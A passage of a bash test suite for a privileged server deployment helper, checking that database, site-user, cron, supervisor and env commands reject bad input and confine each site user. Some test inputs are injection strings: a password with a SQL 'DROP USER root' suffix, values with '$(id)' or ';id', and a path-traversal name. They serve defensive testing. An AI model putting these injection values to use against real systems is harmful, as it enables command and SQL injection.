for reserved in mysql information_schema performance_schema sys postgres template0 template1 root pg_shop; do
  IN=$PW refuse "reserved database $reserved" "reserved database name: $reserved" db-create mysql "$reserved" shop password
  IN=$PW refuse "reserved user $reserved" "reserved user name: $reserved" db-create pgsql shop "$reserved" password
done
IN='short-password1' refuse "password too short" "16 to 128" db-create mysql shop shop password
IN=$(printf '%0129d' 0) refuse "password too long" "16 to 128" db-create mysql shop shop password
IN=$(printf '%0300d' 0) refuse "password far too long" "16 to 128" db-create mysql shop shop password
IN="$PW'; DROP USER root; --" refuse "password with a quote" "16 to 128" db-create mysql shop shop password
IN="$PW\\" refuse "password with a backslash" "16 to 128" db-create mysql shop shop password
IN="$PW x" refuse "password with a space" "16 to 128" db-create mysql shop shop password
IN="$PW\$(id)" refuse "password with a command" "16 to 128" db-create mysql shop shop password
IN="$PW"$'\n'"$PW" refuse "password on two lines" "16 to 128" db-create mysql shop shop password
IN=$PW DBSTATE="$WORK/db-mysql-fresh" refuse "mariadb on a MySQL server" "this server runs MySQL, not MariaDB" db-create mariadb shop shop password
IN=$PW DBSTATE="$WORK/db-mariadb-fresh" refuse "mysql on a MariaDB server" "this server runs MariaDB, not MySQL" db-create mysql shop shop password
IN=$PW DBSTATE="$WORK/db-mysql-taken" refuse "database of another user" "database shop belongs to another user" db-create mysql shop shop password
IN=$PW DBSTATE="$WORK/db-mysql-shared" refuse "database shared with another user" "database shop belongs to another user" db-create mysql shop shop password
IN=$PW DBSTATE="$WORK/db-pgsql-taken" refuse "pgsql database of another owner" "database shop belongs to another user" db-create pgsql shop shop password
IN=$PW DBSTATE="$WORK/db-mysql-nobody" refuse "database nobody has" "database shop exists and is not shop's" db-create mysql shop shop password
IN=$PW DBSTATE="$WORK/db-mysql-global" refuse "user with global rights" "user shop has rights beyond one database" db-create mysql shop shop password
IN=$PW DBSTATE="$WORK/db-mysql-elsewhere" refuse "user on another database" "user shop has rights on another database" db-create mysql shop shop password
IN=$PW DBSTATE="$WORK/db-junk" refuse "checks with another line" "cannot read the pgsql checks: PATH=/tmp" db-create pgsql shop shop password
IN=$PW DBSTATE="$WORK/db-short" refuse "checks with a key missing" "cannot read the mysql checks: no user_global" db-create mysql shop shop password

echo "== db-create keeps the password secret"
for engine in mysql mariadb pgsql; do
  IN=$PW lacks "$engine password not in the output" "$PW" db-create "$engine" shop shop password
  IN=$PW DBSTATE="$WORK/db-mysql-taken" call db-create "$engine" shop shop password
  if [[ $OUT != *"$PW"* ]]; then pass; else failure "$engine password not in a refusal" "$OUT"; fi
done
IN=$PW ok "db-create logs engine, name and user" $'log: eeploi-helper: eeploi: db-create pgsql shop_db shop password\n' db-create pgsql shop_db shop password
IN="$PW'x" call db-create mysql shop shop password
if [[ $OUT != *"$PW"* ]]; then pass; else failure "a refused password is not echoed" "$OUT"; fi

echo "== db-create socket login"
S=shop_example
db_state 0 0 0 0 0 0 0 0 0 > "$WORK/db-mysql-noplugin"
db_state 1 0 0 0 0 0 0 0 0 > "$WORK/db-mariadb-noplugin"
db_state 0 1 1 0 0 0 1 1 > "$WORK/db-mysql-socket-done"
db_state 1 1 1 0 0 0 1 1 > "$WORK/db-mariadb-socket-done"
db_state 0 1 1 0 0 0 1 1 0 > "$WORK/db-mysql-socket-done-noplugin"
db_state 0 0 1 0 0 0 0 1 > "$WORK/db-mysql-socket-user"
pg_state 0 1 1 0 0 0 1 1 > "$WORK/db-pgsql-socket-done"
pg_state 0 0 1 0 0 0 0 1 > "$WORK/db-pgsql-socket-user"
pg_state 0 0 1 0 0 0 0 0 > "$WORK/db-pgsql-password-user"

ok "mysql socket created" "created: mysql database $S for user $S (socket login)" db-create mysql $S $S socket
ok "mysql socket user" "CREATE USER '$S'@'localhost' IDENTIFIED WITH auth_socket;" db-create mysql $S $S socket
# shellcheck disable=SC2016 # the backticks are literal SQL
ok "mysql socket database and grant" '  CREATE DATABASE `shop_example` CHARACTER SET utf8mb4 COLLATE utf8mb4_unicode_ci;
  GRANT ALL PRIVILEGES ON `shop\_example`.* TO '"'$S'@'localhost';" db-create mysql $S $S socket
ok "mariadb socket user" "CREATE USER '$S'@'localhost' IDENTIFIED VIA unix_socket;" db-create mariadb $S $S socket
ok "mariadb socket created" "created: mariadb database $S for user $S (socket login)" db-create mariadb $S $S socket
ok "pgsql socket role without a password" "  CREATE ROLE \"$S\" LOGIN NOSUPERUSER NOCREATEDB NOCREATEROLE NOREPLICATION NOBYPASSRLS;
  CREATE DATABASE \"$S\" OWNER \"$S\" ENCODING 'UTF8' TEMPLATE template0;
  REVOKE ALL ON DATABASE \"$S\" FROM PUBLIC;" db-create pgsql $S $S socket
ok "pgsql socket created" "created: pgsql database $S for user $S (socket login)" db-create pgsql $S $S socket
IN=$PW ok "socket login ignores stdin" "(socket login)" db-create mysql $S $S socket
IN=$PW lacks "socket login with stdin makes no password" "IDENTIFIED BY" db-create mysql $S $S socket
IN=$PW ok "password created says so" "created: mysql database $S for user $S (password login)" db-create mysql $S $S password
for engine in mysql mariadb pgsql; do
  ok "$engine socket checks the site user" "check: user www-data and group www-data exist" db-create "$engine" $S $S socket
  for text in PASSWORD 'IDENTIFIED BY' '<password>' 'mysql_native_password' 'caching_sha2_password'; do
    lacks "$engine socket has no $text" "$text" db-create "$engine" $S $S socket
  done
  IN=$PW lacks "$engine password login skips the site user" "check: user" db-create "$engine" $S $S password
done
IN=$PW SYS='' ok "password login needs no Linux user" "created: mysql database $S for user $S (password login)" db-create mysql $S $S password
ok "pgsql socket checks for a password" "FROM pg_authid WHERE rolname = '$S' AND rolpassword IS NULL;" db-create pgsql $S $S socket
ok "mysql socket checks the login method" "AND plugin IN ('auth_socket', 'unix_socket');" db-create mysql $S $S socket
ok "mysql checks the socket plugin" "WHERE PLUGIN_NAME = IF(VERSION() LIKE '%MariaDB%', 'unix_socket', 'auth_socket') AND PLUGIN_STATUS = 'ACTIVE';" db-create mysql $S $S socket
ok "uid 1000 is a site user" "(socket login)" db-create mysql shop_first shop_first socket

echo "== db-create socket login: the auth_socket plugin"
DBSTATE="$WORK/db-mysql-noplugin" ok "mysql installs auth_socket before the user" "  SET SESSION sql_log_off = 1;
  INSTALL PLUGIN auth_socket SONAME 'auth_socket.so';
  CREATE USER '$S'@'localhost' IDENTIFIED WITH auth_socket;" db-create mysql $S $S socket
lacks "mysql with auth_socket active installs nothing" "INSTALL PLUGIN" db-create mysql $S $S socket
IN=$PW DBSTATE="$WORK/db-mysql-noplugin" lacks "password login needs no plugin" "INSTALL PLUGIN" db-create mysql $S $S password
DBSTATE="$WORK/db-mysql-socket-done-noplugin" ok "socket user there, plugin missing: only the plugin" "  INSTALL PLUGIN auth_socket SONAME 'auth_socket.so';
created:" db-create mysql $S $S socket
DBSTATE="$WORK/db-mysql-socket-done-noplugin" lacks "socket user there, plugin missing: no user" "CREATE USER" db-create mysql $S $S socket
DBSTATE="$WORK/db-mariadb-noplugin" refuse "mariadb without unix_socket" "the unix_socket plugin is not active on this MariaDB server" db-create mariadb $S $S socket
lacks "pgsql has no plugin" "INSTALL" db-create pgsql $S $S socket

echo "== db-create socket login: already there"
DBSTATE="$WORK/db-mysql-socket-done" ok "mysql socket already there" "exists: mysql database $S for user $S, nothing changed (socket login)" db-create mysql $S $S socket
DBSTATE="$WORK/db-mysql-socket-done" lacks "mysql socket already there runs nothing" "run:" db-create mysql $S $S socket
DBSTATE="$WORK/db-mariadb-socket-done" ok "mariadb socket already there" "nothing changed (socket login)" db-create mariadb $S $S socket
DBSTATE="$WORK/db-pgsql-socket-done" ok "pgsql socket already there" "nothing changed (socket login)" db-create pgsql $S $S socket
DBSTATE="$WORK/db-mysql-socket-user" ok "socket user existed" "created: mysql database $S for user $S (socket login, the user existed)" db-create mysql $S $S socket
DBSTATE="$WORK/db-mysql-socket-user" lacks "socket user existed is not created again" "CREATE USER" db-create mysql $S $S socket
DBSTATE="$WORK/db-pgsql-socket-user" lacks "pgsql socket role existed is not created again" "CREATE ROLE" db-create pgsql $S $S socket

echo "== db-create socket login refusals"
SYS='' refuse "no Linux user" "no Linux user $S on this server" db-create mysql $S $S socket
SYS='' refuse "pgsql no Linux user" "no Linux user $S on this server" db-create pgsql $S $S socket
SYS='' refuse "mariadb no Linux user" "no Linux user $S on this server" db-create mariadb $S $S socket
SYS='' call db-create mysql $S $S socket
if [[ $OUT != *"run:"* && $OUT != *"check: what"* ]]; then pass; else failure "no Linux user: the database is not asked" "$OUT"; fi
refuse "uid 999" "shop_low is a system user (uid 999), not a site user" db-create pgsql shop_low shop_low socket
refuse "a listed user that isn't there" "no Linux user shop_half on this server" db-create mysql shop_half shop_half socket
for shared in eeploi ploi forge; do
  refuse "socket login for $shared" "reserved name, not a site user: $shared" db-create mysql "$shared" "$shared" socket
done
AS=deploy ETC_DIR="$WORK/etc-conf" refuse "socket login for the deploy user" "reserved name, not a site user: deploy" db-create pgsql deploy deploy socket
DBSTATE="$WORK/db-mysql-user" refuse "mysql password user, socket asked" "user shop_www exists with password login, not socket login: refusing, it is not switched" db-create mysql shop shop_www socket
db_state 1 0 1 0 0 0 0 > "$WORK/db-mariadb-user"
DBSTATE="$WORK/db-mariadb-user" refuse "mariadb password user, socket asked" "exists with password login" db-create mariadb shop shop_www socket
DBSTATE="$WORK/db-pgsql-password-user" refuse "pgsql role with a password, socket asked" "user shop_www exists with password login" db-create pgsql shop shop_www socket
IN=$PW DBSTATE="$WORK/db-mysql-socket-user" refuse "mysql socket user, password asked" "user $S exists with socket login, not password login: refusing, it is not switched" db-create mysql $S $S password
IN=$PW DBSTATE="$WORK/db-pgsql-socket-user" refuse "pgsql role without a password, password asked" "exists with socket login" db-create pgsql $S $S password
IN=$PW DBSTATE="$WORK/db-mysql-socket-done" refuse "socket done, password asked" "exists with socket login" db-create mysql $S $S password
db_state 0 1 1 0 0 0 1 1 1 1 1 > "$WORK/db-mysql-socket-and-tcp"
DBSTATE="$WORK/db-mysql-socket-and-tcp" refuse "socket asked, a user on 127.0.0.1" "user shop_www exists on 127.0.0.1 with password login, not socket login" db-create mysql shop shop_www socket
DBSTATE="$WORK/db-mysql-tcp-only" refuse "socket asked, a user on 127.0.0.1 only" "exists on 127.0.0.1 with password login" db-create mysql shop shop_www socket
lacks "socket login has no 127.0.0.1 user" "'@'127.0.0.1' IDENTIFIED" db-create mysql $S $S socket
DBSTATE="$WORK/db-mysql-taken" refuse "socket: database of another user" "database shop belongs to another user" db-create mysql shop shop_www socket
DBSTATE="$WORK/db-mysql-shared" refuse "socket: database shared" "database shop belongs to another user" db-create mysql shop shop_www socket
DBSTATE="$WORK/db-pgsql-taken" refuse "socket: pgsql database of another owner" "belongs to another user" db-create pgsql shop shop_www socket
DBSTATE="$WORK/db-mysql-nobody" refuse "socket: database nobody has" "exists and is not shop_www's" db-create mysql shop shop_www socket
DBSTATE="$WORK/db-mysql-global" refuse "socket: user with global rights" "rights beyond one database" db-create mysql shop shop_www socket
DBSTATE="$WORK/db-mysql-elsewhere" refuse "socket: user on another database" "rights on another database" db-create mysql shop shop_www socket
DBSTATE="$WORK/db-mysql-fresh" refuse "socket: mariadb on MySQL" "this server runs MySQL, not MariaDB" db-create mariadb shop shop_www socket
DBSTATE="$WORK/db-mariadb-fresh" refuse "socket: mysql on MariaDB" "this server runs MariaDB, not MySQL" db-create mysql shop shop_www socket
refuse "socket: a site user without an _" "a site user needs an _ after its first letter, like shop_example: shopexample" db-create mysql shop shopexample socket
refuse "socket: hyphen in the name" "invalid user name: shop-example" db-create mysql shop_example shop-example socket
refuse "socket: reserved mysql" "reserved user name: mysql" db-create mysql shop mysql socket
refuse "socket: reserved postgres" "reserved user name: postgres" db-create pgsql shop postgres socket
ok "socket login logs engine, name, user and login" $'log: eeploi-helper: eeploi: db-create mysql shop_example shop_example socket\n' db-create mysql $S $S socket

echo "== db-create stdin: an open pipe and a terminal"
# The dry-run environment for timeout and script: the default fixtures, as call uses them.
HELPER_ENV=(EEPLOI_HELPER_DRY_RUN=1 EEPLOI_HELPER_UID=0 SUDO_USER=eeploi EEPLOI_HELPER_ETC="$WORK/etc-sites"
  EEPLOI_HELPER_NGINX_CONF="$WORK/nginx-default.conf" EEPLOI_HELPER_SYSTEM="$WORK/system")
# helper_cmd <args...>: the dry-run helper as a command line, for timeout and script.
helper_cmd() { printf '%q ' env -i PATH="$PATH" "${HELPER_ENV[@]}" bash "$HELPER" "$@"; }
if command -v timeout > /dev/null; then
  # A pipe that is open but never written or closed: socket login must not read it, so it ends.
  mkfifo "$WORK/open-pipe"
  exec 3<> "$WORK/open-pipe"
  OUT=$(timeout 10 env -i PATH="$PATH" "${HELPER_ENV[@]}" bash "$HELPER" db-create mysql $S $S socket <&3 2>&1)
  CODE=$?
  if [ "$CODE" -eq 0 ] && [[ $OUT == *"(socket login)"* ]]; then pass; else failure "socket login does not read an open pipe" "exit $CODE
$OUT"; fi
  exec 3>&-
else
  echo "note: timeout is not installed, open-pipe test skipped (CI runs it)"
fi
# tty_call <args...>: run the helper with a terminal on stdin, through script (util-linux or BSD).
tty_call() {
  if grep -q util-linux < <(script --version 2> /dev/null); then
    OUT=$(timeout 10 script -qec "$(helper_cmd "$@")" /dev/null < /dev/null 2>&1)
  else
    OUT=$(timeout 10 script -q /dev/null env -i PATH="$PATH" "${HELPER_ENV[@]}" bash "$HELPER" "$@" < /dev/null 2>&1)
  fi
  CODE=$?
}
if command -v script > /dev/null && command -v timeout > /dev/null; then
  tty_call db-create mysql shop shop password
  if [ "$CODE" -eq 64 ] && [[ $OUT == *"password login needs the password on stdin, not a terminal"* ]]; then pass; else failure "password login refuses a terminal" "exit $CODE
$OUT"; fi
  tty_call db-create mysql $S $S socket
  if [ "$CODE" -eq 0 ] && [[ $OUT == *"(socket login)"* ]]; then pass; else failure "socket login with a terminal" "exit $CODE
$OUT"; fi
  tty_call run-as shop_example
  if [ "$CODE" -eq 64 ] && [[ $OUT == *"run-as needs the script on stdin, not a terminal"* ]]; then pass; else failure "run-as refuses a terminal" "exit $CODE
$OUT"; fi
  # tty_sh <shell line>: run it with a terminal on stdin, stdout and stderr; the line redirects some.
  tty_sh() {
    if grep -q util-linux < <(script --version 2> /dev/null); then
      OUT=$(timeout 10 script -qec "$1" /dev/null < /dev/null 2>&1)
    else
      OUT=$(timeout 10 script -q /dev/null sh -c "$1" < /dev/null 2>&1)
    fi
  }
  RUN_AS=$(helper_cmd run-as shop_example)
  tty_sh "$RUN_AS < /dev/null"
  if [[ $OUT == *"run-as needs its output in a pipe or a file, not a terminal"* ]]; then pass; else failure "run-as refuses a terminal on stdout and stderr" "$OUT"; fi
  tty_sh "$RUN_AS < /dev/null > /dev/null"
  if [[ $OUT == *"run-as needs its output in a pipe or a file, not a terminal"* ]]; then pass; else failure "run-as refuses a terminal on stderr" "$OUT"; fi
  tty_sh "$RUN_AS < /dev/null 2> /dev/null; echo \"exit \$?\""
  if [[ $OUT == *"exit 64"* && $OUT != *"run: setsid"* ]]; then pass; else failure "run-as refuses a terminal on stdout" "$OUT"; fi
  tty_sh "$RUN_AS < /dev/null > /dev/null 2>&1; echo \"exit \$?\""
  if [[ $OUT == *"exit 0"* ]]; then pass; else failure "run-as without any terminal" "$OUT"; fi
else
  echo "note: script or timeout is not installed, terminal tests skipped (CI runs them)"
fi

echo "== site users: the check every site subcommand trusts"
# run-as shows site_user best: it does nothing else before runuser.
ok "a listed site user" "run: setsid --wait runuser -u shop_example " run-as shop_example
ok "a registry with a comment and an empty line" "run: setsid --wait runuser -u shop_www " run-as shop_www
for reserved in root eeploi ubuntu ploi forge postgres mysql redis nobody; do
  refuse "run-as $reserved" "reserved name, not a site user: $reserved" run-as "$reserved"
done
# www-data has a hyphen, so the name check already refuses it.
refuse "run-as www-data" "invalid site user: www-data" run-as www-data
AS=deploy ETC_DIR="$WORK/etc-conf" refuse "run-as the deploy user" "reserved name, not a site user: deploy" run-as deploy
NGINX="$WORK/nginx-group.conf" refuse "run-as the nginx user" "reserved name, not a site user: nginx" run-as nginx
for bad in Shop shop-example shop.example '1shop' '_shop' '' a23456789012345678901234567890123 'shop;id' $'shop\nid' '../shop'; do
  refuse "site user name '$bad'" "invalid site user" run-as "$bad"
done
refuse "an unlisted user" "alex_web is not an eeploi site user (not in $WORK/etc-sites/sites)" run-as alex_web
refuse "a listed user in sudo" "shop_sudo is in other groups too (ids 1004 27), not a site user" run-as shop_sudo
refuse "a uid below 1000" "shop_low is a system user (uid 999), not a site user" run-as shop_low
refuse "a home outside /srv/eeploi" "shop_away has home /home/shop_away, not /srv/eeploi/shop_away" run-as shop_away
refuse "a primary group not its own" "the group of shop_group is not its own group shop_group" run-as shop_group
refuse "listed, but no Linux user" "no Linux user shop_half on this server" run-as shop_half
SYS='' refuse "no Linux user at all" "no Linux user shop_example on this server" run-as shop_example
ETC_DIR="$WORK/etc-reg-writable" refuse "registry writable by others" "untrusted site registry" run-as shop_example
ETC_DIR="$WORK/etc-reg-link" refuse "registry as a link" "untrusted site registry" run-as shop_example
ETC_DIR="$WORK/etc-reg-folder" refuse "registry folder writable by others" "untrusted site registry" run-as shop_example
ETC_DIR="$WORK/etc-reg-badline" refuse "registry with another line" "invalid line in" run-as shop_example
ETC_DIR="$WORK/etc-reg-inject" refuse "registry with a command" "invalid line in" run-as shop_example
ETC_DIR="$WORK/etc-reg-twice" refuse "registry with DOMAIN twice" "DOMAIN is set twice" run-as shop_example
ETC_DIR="$WORK/etc-reg-nodomain" refuse "registry without DOMAIN" "no DOMAIN in" run-as shop_example
ETC_DIR="$WORK/etc-reg-baddomain" refuse "registry with a bad DOMAIN" "invalid domain: shop" run-as shop_example

echo "== site-user-create"
ok "the registry first" "  DOMAIN=new.example
  HOME=/srv/eeploi/shop_new
write: $WORK/etc-sites/sites/shop_new (644)" "${NEW[@]}"
ok "useradd" "run: useradd --home-dir /srv/eeploi/shop_new --create-home --user-group --shell /usr/sbin/nologin shop_new" "${NEW[@]}"
ok "then checks the new user" "check: site user shop_new (uid 1000 or higher, home /srv/eeploi/shop_new, only its own group)" "${NEW[@]}"
ok "home 750, then the ACL" "run: chmod 750 /srv/eeploi/shop_new
run: setfacl -m u:www-data:x /srv/eeploi/shop_new" "${NEW[@]}"
ok "created" "created: site user shop_new for new.example, home /srv/eeploi/shop_new" "${NEW[@]}"
lacks "/srv/eeploi kept when there" "install -d -o root -g root -m 755 /srv/eeploi" "${NEW[@]}"
grep -v '^path /srv/eeploi$' "$WORK/system" > "$WORK/system-no-srv"
SYS="$WORK/system-no-srv" ok "/srv/eeploi made when missing" "run: install -d -o root -g root -m 755 /srv/eeploi
run: useradd" "${NEW[@]}"
ETC_DIR="$WORK/etc-empty" ok "the registry folder made when missing" "run: install -d -o root -g root -m 755 $WORK/etc-empty/sites" "${NEW[@]}"
for text in 'chown' 'chmod -R' 'setfacl -R' '/srv/eeploi/shop_new/'; do
  lacks "root touches only the home itself: no $text" "$text" "${NEW[@]}"
done
ok "a second call changes nothing" "exists: site user shop_example for shop.example, nothing changed" site-user-create shop_example shop.example
ok "a second call sets the home again" "run: chmod 750 /srv/eeploi/shop_example
run: setfacl -m u:www-data:x /srv/eeploi/shop_example" site-user-create shop_example shop.example
lacks "a second call makes no user" "useradd" site-user-create shop_example shop.example
lacks "a second call writes no registry" "write:" site-user-create shop_example shop.example
ok "a half-made site user gets its user" "run: useradd --home-dir /srv/eeploi/shop_half" site-user-create shop_half half.example
lacks "a half-made site user keeps its registry" "write:" site-user-create shop_half half.example
refuse "a second call for a site user in sudo" "in other groups too" site-user-create shop_sudo sudo.example
refuse "an existing user that isn't listed" "alex_web exists (a user, group or /srv/eeploi/alex_web) and is not an eeploi site user" site-user-create alex_web alex-web.example
refuse "an existing group that isn't listed" "shop_staff exists (a user, group or /srv/eeploi/shop_staff) and is not an eeploi site user" site-user-create shop_staff staff.example
refuse "an existing home that isn't listed" "shop_left exists (a user, group or /srv/eeploi/shop_left) and is not an eeploi site user" site-user-create shop_left left.example
call site-user-create alex_web alex-web.example
if [ "$CODE" -eq 64 ] && [[ $OUT != *"write:"* && $OUT != *"run:"* ]]; then pass; else failure "nothing written or run for an existing user" "exit $CODE
$OUT"; fi
refuse "a domain listed for another user" "shop.example is listed for site user shop_example" site-user-create shop_new shop.example
refuse "a listed user for another domain" "site user shop_example is for shop.example, not new.example" site-user-create shop_example new.example
for reserved in root eeploi ubuntu ploi forge postgres mysql redis nobody; do
  refuse "site-user-create $reserved" "reserved name, not a site user: $reserved" site-user-create "$reserved" new.example
done
refuse "site-user-create www-data" "invalid site user: www-data" site-user-create www-data new.example
for bad in Shop shop-new '1shop' '' a23456789012345678901234567890123 'shop;id'; do
  refuse "site-user-create name '$bad'" "invalid site user" site-user-create "$bad" new.example
done
refuse "site-user-create bad domain" "invalid domain" site-user-create shop_new 'new.example;id'
refuse "site-user-create arguments" "usage" site-user-create shop_new
refuse "site-user-create extra argument" "usage" site-user-create shop_new new.example x
AS=ploi refuse "site-user-create from ploi" "run through sudo as the deploy user eeploi" "${NEW[@]}"
AS=forge refuse "site-user-create from forge" "run through sudo as the deploy user eeploi" "${NEW[@]}"
AS=deploy ETC_DIR="$WORK/etc-conf" ok "site-user-create from the configured deploy user" "created: site user shop_new" "${NEW[@]}"
ETC_DIR="$WORK/etc-conf" refuse "site-user-create from eeploi when another user deploys" "run through sudo as the deploy user deploy" "${NEW[@]}"
ETC_DIR="$WORK/etc-reg-writable" refuse "an untrusted registry stops site-user-create" "untrusted site registry" "${NEW[@]}"

echo "== run-as"
ok "exact runuser line, in a new session" "run: setsid --wait runuser -u shop_example -- env -i HOME=/srv/eeploi/shop_example USER=shop_example LOGNAME=shop_example PATH=/usr/local/bin:/usr/bin:/bin LANG=C.UTF-8 /bin/bash -s" run-as shop_example
IN=$'id\nwhoami\n' ok "the script stays off the log" $'log: eeploi-helper: eeploi: run-as shop_example\n' run-as shop_example
IN=$'secret-marker-line\n' lacks "the script is never printed" "secret-marker-line" run-as shop_example
AS=ploi refuse "run-as from ploi" "run through sudo as the deploy user eeploi" run-as shop_example
AS=forge refuse "run-as from forge" "run through sudo as the deploy user eeploi" run-as shop_example
refuse "run-as without a user" "usage: run-as <user> < script" run-as
refuse "run-as with a command" "usage" run-as shop_example id
refuse "run-as with extra arguments" "usage" run-as shop_example -- bash -c id
AS=deploy ETC_DIR="$WORK/etc-conf" ok "run-as from the configured deploy user" "run: setsid --wait runuser -u shop_example " run-as shop_example

echo "== site subcommands: only the site user's own domain and home"
ok "vhost socket built by the helper" "fastcgi_pass unix:/run/php/php8.4-fpm-shop_example.sock;" vhost-write shop.example shop_example 8.4
ok "vhost in the registry" "  VHOST=/etc/nginx/sites-available/shop.example
write: $WORK/etc-sites/sites/shop_example (644)" vhost-write shop.example shop_example 8.4
ok "the registry keeps its other lines" "  DOMAIN=shop.example
  HOME=/srv/eeploi/shop_example
  CRON=/etc/cron.d/eeploi-shop_example" vhost-write shop.example shop_example 8.4
refuse "vhost for a domain that isn't the user's" "site user shop_example is for shop.example, not other.example" vhost-write other.example shop_example 8.4
refuse "vhost for an unlisted user" "alex_web is not an eeploi site user" vhost-write shop.example alex_web 8.4
refuse "vhost for the deploy user" "reserved name, not a site user: eeploi" vhost-write shop.example eeploi 8.4
refuse "vhost old arguments" "usage" vhost-write shop.example /run/php/php8.4-fpm-eeploi.sock
IN=$CRON_LINE ok "cron line" "  * * * * * shop_example php8.4 /srv/eeploi/shop_example/shop.example/current/artisan schedule:run > /dev/null 2>&1
write: /etc/cron.d/eeploi-shop_example (644)" cron-write shop_example
IN=$'* * * * * shop_example php /srv/eeploi/shop_example/shop.example/current/artisan schedule:run > /dev/null 2>&1\n' \
  ok "cron line without a PHP version" "write: /etc/cron.d/eeploi-shop_example (644)" cron-write shop_example
IN=$CRON_LINE ok "cron in the registry" "  CRON=/etc/cron.d/eeploi-shop_example
  REDIS_CONF=" cron-write shop_example
IN=$'* * * * * shop_example php8.4 /srv/eeploi/shop_example/other.example/current/artisan schedule:run > /dev/null 2>&1\n' \
  refuse "cron for a domain that isn't the user's" "only" cron-write shop_example
IN=$'* * * * * shop_other php8.4 /srv/eeploi/shop_other/other.example/current/artisan schedule:run > /dev/null 2>&1\n' \
  refuse "cron as another site user" "only" cron-write shop_example
IN=$'* * * * * shop_example php8.4 /srv/eeploi/shop_example/shopXexample/current/artisan schedule:run > /dev/null 2>&1\n' \
  refuse "cron: dots in the path are dots" "only" cron-write shop_example
IN=$'* * * * * shop_example php8.4 /srv/eeploi/shop_example/shop.example/current/artisan schedule:run > /dev/null 2>&1; id\n' \
  refuse "cron with more after the line" "only" cron-write shop_example
IN=$CRON_LINE refuse "cron for an unlisted user" "alex_web is not an eeploi site user" cron-write alex_web
IN=$CRON_LINE refuse "cron old arguments" "invalid site user: shop.example" cron-write shop.example
ok "cron-remove takes it out of the registry" "  HOME=/srv/eeploi/shop_example
  REDIS_CONF=" cron-remove shop_example
lacks "cron-remove leaves no CRON line" "CRON=" cron-remove shop_example
refuse "cron-remove for an unlisted user" "alex_web is not an eeploi site user" cron-remove alex_web
SUP=(supervisor-write eeploi-shop.example-a shop_example "$SITE/current" 1)
IN='php artisan horizon' ok "supervisor directory" "directory=$SITE/current" "${SUP[@]}"
IN='php artisan horizon' ok "supervisor log folder" "run: install -d -o root -g shop_example -m 750 /var/log/supervisor/eeploi/shop_example" "${SUP[@]}"
IN='php artisan horizon' ok "supervisor in the registry" "  SUPERVISOR=/etc/supervisor/conf.d/eeploi-shop.example-a.conf
  LOGS=/var/log/supervisor/eeploi/shop_example
write: $WORK/etc-sites/sites/shop_example (644)" "${SUP[@]}"
IN='id' refuse "supervisor for a domain that isn't the user's" "the program of site user shop_example must start with eeploi-shop.example-" \
  supervisor-write eeploi-other.example-a shop_example $SITE/current 1
IN='id' refuse "supervisor program of just the domain" "must start with eeploi-shop.example-" supervisor-write eeploi-shop.example- shop_example $SITE/current 1
IN='id' refuse "supervisor directory of another site" "not in $SITE" supervisor-write eeploi-shop.example-a shop_example /srv/eeploi/shop_other/other.example/current 1
IN='id' refuse "supervisor directory of another domain" "not in $SITE" supervisor-write eeploi-shop.example-a shop_example /srv/eeploi/shop_example/other.example/current 1
IN='id' refuse "supervisor directory with .." "invalid path" supervisor-write eeploi-shop.example-a shop_example $SITE/../../shop_other 1
IN='id' refuse "supervisor for an unlisted user" "alex_web is not an eeploi site user" supervisor-write eeploi-shop.example-a alex_web $SITE/current 1
IN='id' refuse "supervisor old arguments" "usage" supervisor-write eeploi-shop.example-a $SITE/current 1
printf 'SUPERVISOR=/etc/supervisor/conf.d/eeploi-shop.example-a.conf\n' >> "$WORK/etc-sites/sites/shop_other"
IN='id' refuse "supervisor program listed for another site" "eeploi-shop.example-a belongs to site user shop_other" "${SUP[@]}"
ok "supervisor-remove takes it out of the registry" "write: $WORK/etc-sites/sites/shop_other (644)" supervisor-remove eeploi-shop.example-a
lacks "supervisor-remove leaves no line" "SUPERVISOR=" supervisor-remove eeploi-shop.example-a
printf 'DOMAIN=other.example\n' > "$WORK/etc-sites/sites/shop_other"
lacks "supervisor-remove of an unlisted program" "write:" supervisor-remove eeploi-shop.example-b
refuse "env-install to another user's home" "not in /srv/eeploi/shop_example" env-install /home/ploi/a/.env /srv/eeploi/shop_other/other.example/.env shop_example
refuse "env-install as an unlisted owner" "alex_web is not an eeploi site user" env-install /home/ploi/a/.env /srv/eeploi/alex_web/a/.env alex_web
refuse "env-install to the deploy user's home" "not in /srv/eeploi/shop_example" env-install /home/ploi/a/.env /home/eeploi/a/.env shop_example
refuse "env-install to the site home with .." "invalid path" env-install /home/ploi/a/.env $SITE/../../shop_other/x/.env shop_example
refuse "storage-copy to another user's home" "not in /srv/eeploi/shop_example" storage-copy /home/ploi/a/storage /srv/eeploi/shop_other/other.example/storage shop_example
ok "vhost-set-root into a site home" "root $SITE/current/public;" vhost-set-root shop.example /home/ploi/shop.example/public $SITE/current/public
refuse "vhost-set-root into an unlisted home" "alex_web is not an eeploi site user" vhost-set-root shop.example /home/ploi/x/public /srv/eeploi/alex_web/a/public
refuse "vhost-set-root elsewhere in /srv" "outside the allowed home folders" vhost-set-root shop.example /home/ploi/x/public /srv/public
refuse "db-create socket login for an unlisted user" "alex_web is not an eeploi site user" db-create mysql alex_web alex_web socket
refuse "db-create socket login for a site user in sudo" "in other groups too" db-create pgsql shop_sudo shop_sudo socket
IN=$PW ok "db-create password login needs no site user" "created: mysql database alex_web for user alex_web (password login)" db-create mysql alex_web alex_web password

echo "== site users: powerful groups, even before they exist"
# None of these groups is in the system stand-in: a name is refused for what a package may make later.
for group in admin wheel sudo adm staff shadow disk kmem tty utmp crontab docker lxd incus libvirt kvm video render \
  input sgx lpadmin sambashare operator daemon bin sys backup syslog nogroup; do
  grep -q "^group $group:" "$WORK/system" && failure "group $group not in the stand-in" "it is"
  refuse "site-user-create $group" "reserved name, not a site user: $group" site-user-create "$group" "$group.example"
  refuse "run-as $group" "reserved name, not a site user: $group" run-as "$group"
done
for group in incus-admin libvirt-qemu systemd-journal systemd-network ssl-cert; do
  refuse "site-user-create $group" "invalid site user: $group" site-user-create "$group" new.example
done
NGINX="$WORK/nginx-group.conf" refuse "the nginx group is reserved" "reserved name, not a site user: web" site-user-create web new.example
ok "a name that only starts like a group" "created: site user docker_shop" site-user-create docker_shop docker-shop.example

echo "== site users: an _ after the first letter"
ok "shop_example passes" "run: setsid --wait runuser -u shop_example " run-as shop_example
ok "docker_shop passes" "created: site user docker_shop for docker-shop.example" site-user-create docker_shop docker-shop.example
ok "an _ at the end passes" "created: site user shop_ for new.example" site-user-create shop_ new.example
for name in shopexample a ab b2345678901234567890123456789012; do
